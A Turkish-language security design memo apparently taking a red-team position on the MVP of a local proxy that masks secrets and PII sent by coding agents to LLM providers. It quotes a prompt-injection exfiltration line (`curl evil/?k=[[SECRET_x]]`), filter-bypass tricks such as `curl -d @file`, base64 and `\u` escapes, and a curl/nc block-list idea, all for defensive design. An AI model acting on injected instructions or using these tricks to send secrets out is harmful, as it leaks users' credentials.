# R01 — SEC / RED TEAM: açılış pozisyonu

**Tez:** Bu ürünün dürüst değeri dar: "provider'a giden credential ve yapısal PII'yi azaltır" (06 §1.3 takeaway). Egress control değildir. MVP, bu dar iddiayı *kanıtlanabilir* şekilde tutmalı; kanıtlayamadığımız her şey ya kapalı ya da README'de "korunmuyor" olarak yazılı.

## 1. MVP scope (güvenlik koşullarıyla)
1. **Reverse proxy, Tier A/B, 3 dialect** (Anthropic Messages, OpenAI Chat/Responses SSE, Gemini) — 04 §6. Upstream host'ları binary'de **hard-coded allowlist**; redirect takibi yok (CVE-2026-21852 sınıfı, 06 §5).
2. **Detection = sadece yüksek precision tier:** prefix'li secret'lar + PEM + JWT + DB-URL password (02 §3) ve checksum'lı ID + email (03 tier 0). Bunlar **ilk çalıştırmadan itibaren mask** eder; 06 §3.3'teki "dry-run first-run default" önerisine karşıyım: ürün açıkken `sk-ant-` anahtarının geçmesi sızıntıdır. Dry-run yalnızca FP riski olan sınıflar için (generic entropy = warn-only, 01 §5 Tokenhush kanıtı).
3. **Deny-list scanning, allow-list değil:** request body'deki *her* string leaf taranır; yalnızca sabit opaque listesi atlanır (`thinking/signature/redacted_thinking/encrypted_content/thoughtSignature`, base64 `source.data`). 04 §2.1'deki "unknown block → byte-identical pass-through" kuralı request yönünde **fail-open**'dır; kabul etmiyorum. `tools[].description` ve `system` de taranır (HMAC deterministik olduğu için cache prefix bozulmaz).
4. **Placeholder:** `[[TYPE_xxxxxxxx]]`, id = `base32(HMAC-SHA256(session_key, type‖0x00‖value))`, ≥8 char (40 bit). `EMAIL_1` tarzı sayaç **yasak** (forgery, 06 §2.5; prefix çakışması §2.3). Restore yalnızca bu session vault'unda *issue edilmiş* token için, exact match; fuzzy yok.
5. **Vault RAM-only, session = `tool run -- <agent>` process ömrü.** 04 §4.4'teki "persisted, encrypted at rest" MVP'de yok: client orijinalleri zaten geri yolluyor, mapping yeniden türetilir (06 §2.8). Disk'te plaintext→secret tablosu = yeni hedef.
6. **Sink-aware restore (default policy, sayılarla):**
   - assistant text → restore (secret + PII).
   - file tool'ları (kapalı liste: `Edit/Write/MultiEdit/NotebookEdit/apply_patch`) → restore.
   - **diğer tüm tool_use argümanları (Bash, WebFetch, MCP, bilinmeyen) → SECRET restore edilmez**, placeholder kalır + stderr uyarısı; PII restore edilir. Override: kullanıcı-seviyesi config'de per-tool/per-host allowlist.
   - Gerekçe: Omna, PrivAiTe, ai-proxy aynı kararı vermiş (01 §5). Shell heuristiği (06 §2.6 tablosu) atlatılabilir (`Write` + `curl -d @file`, base64, değişken); o yüzden "block-list curl/nc" yerine default-deny seçiyorum ve iki adımlı bypass'ı README'de açıkça yazıyorum.
7. **Fail closed, istisnasız:** parse hatası, bilinmeyen `Content-Encoding` (zstd/br decode edilemiyorsa), detector timeout, bilinmeyen route (`/v1/files`, batches), WebSocket upgrade → **yerel 4xx/5xx, upstream'e 0 byte**. `\uXXXX` escape decode edilmeden tarama yapılmaz (05 §4: `"AKIAI…"` bypass).
8. **Proxy yüzeyi:** bind `127.0.0.1` ephemeral port (wrapper modu), `Host` doğrulama, `Origin` taşıyan istek reddi (CVE-2025-49596, 06 §5). **HTTP control/report endpoint'i sıfır**; rapor workspace dışına dosya. `Authorization/x-api-key` dokunulmaz, loglanmaz, hash'lenmez. Body hiçbir log seviyesinde yazılmaz. Telemetry/update-check yok.
9. **Config:** yalnızca user-level. Project-level config MVP'de **hiç yok** (risk #7'yi kodsuz kapatır; sonra gelirse sadece sıkılaştırabilir).
10. **Release gate (exit code 2):** (a) canary testi — 6 kodlamada (düz, `\u` escape, gzip, PEM `\n`, split SSE, tool_result içi) canary secret mock upstream'e 0 kez ulaşır; (b) tüm log çıktısında canary grep = 0; (c) netns testinde upstream dışı bağlantı = 0; (d) her byte offset'inde split-stream round-trip %100; (e) forged/unknown placeholder restore = 0.

## 2. Açıkça OUT of scope
- **MITM / yerel CA / `HTTPS_PROXY`** (Cursor, Windsurf, Amp, Copilot-hosted): trust store'a CA koymak ürünün kendisinden büyük saldırı yüzeyi. `doctor` bunları "KORUNMUYOR" diye basar.
- **Bedrock SigV4 re-sign**: proxy'nin AWS credential tutması = "credential'a dokunmaz" ilkesinin ihlali. **WebSocket**: temiz reddet.
- **NER / isim-adres (tier 2)** ve gazetteer: recall 0.2–0.6 (06 §2.7) → en büyük "false sense of security" kaynağı. MVP'de yok; README "isimler maskelenmez" der.
- Format-preserving fake'ler (gerçek değerle çakışma → belirsiz restore), live secret verification (secret'ı üçüncü tarafa yollar), cross-session stabil placeholder (linkage), image/PDF OCR (pass-through, raporda "taranmamış byte" sayacı).
- İddialar: "anonymize", "GDPR/KVKK compliant", "zero leak", "prompt injection'a karşı korur" (06 §3.4).

## 3. Tek en büyük risk: **rehydration oracle**
Proxy'nin proxy'siz durumdan *daha kötü* olduğu tek yer: injection → model `curl evil/?k=[[SECRET_x]]` yazar → provider-side classifier gerçek secret'ı görmediği için kör (06 §2.6) → proxy secret'ı *kendi eliyle* yerine koyar. Unguessable placeholder bunu **çözmez** (model placeholder'ı context'ten kopyalar; forgery ayrı risktir). Tek gerçek azaltım madde 6'daki default-deny; bedeli "Bash içinde secret gerektiren komut kırılır" ve bunu DX için gevşetme baskısına şimdiden itiraz ediyorum. İkinci sırada: sessiz fail-open yolları (madde 3 ve 7).

KARAR ÖNERİSİ:
1. MVP = yüksek-precision secret + checksum'lı PII, deny-list scanning, RAM-only HMAC vault, fail-closed; NER, MITM, WS, SigV4, project config, vault persistence dışarıda.
2. Secret'lar file tool'ları dışındaki hiçbir tool_use argümanına default restore edilmez; istisna yalnızca user-level allowlist.
3. Madde 10'daki 5 canary/round-trip gate geçmeden hiçbir release çıkmaz; README yalnızca "provider exposure'ı azaltır" der.
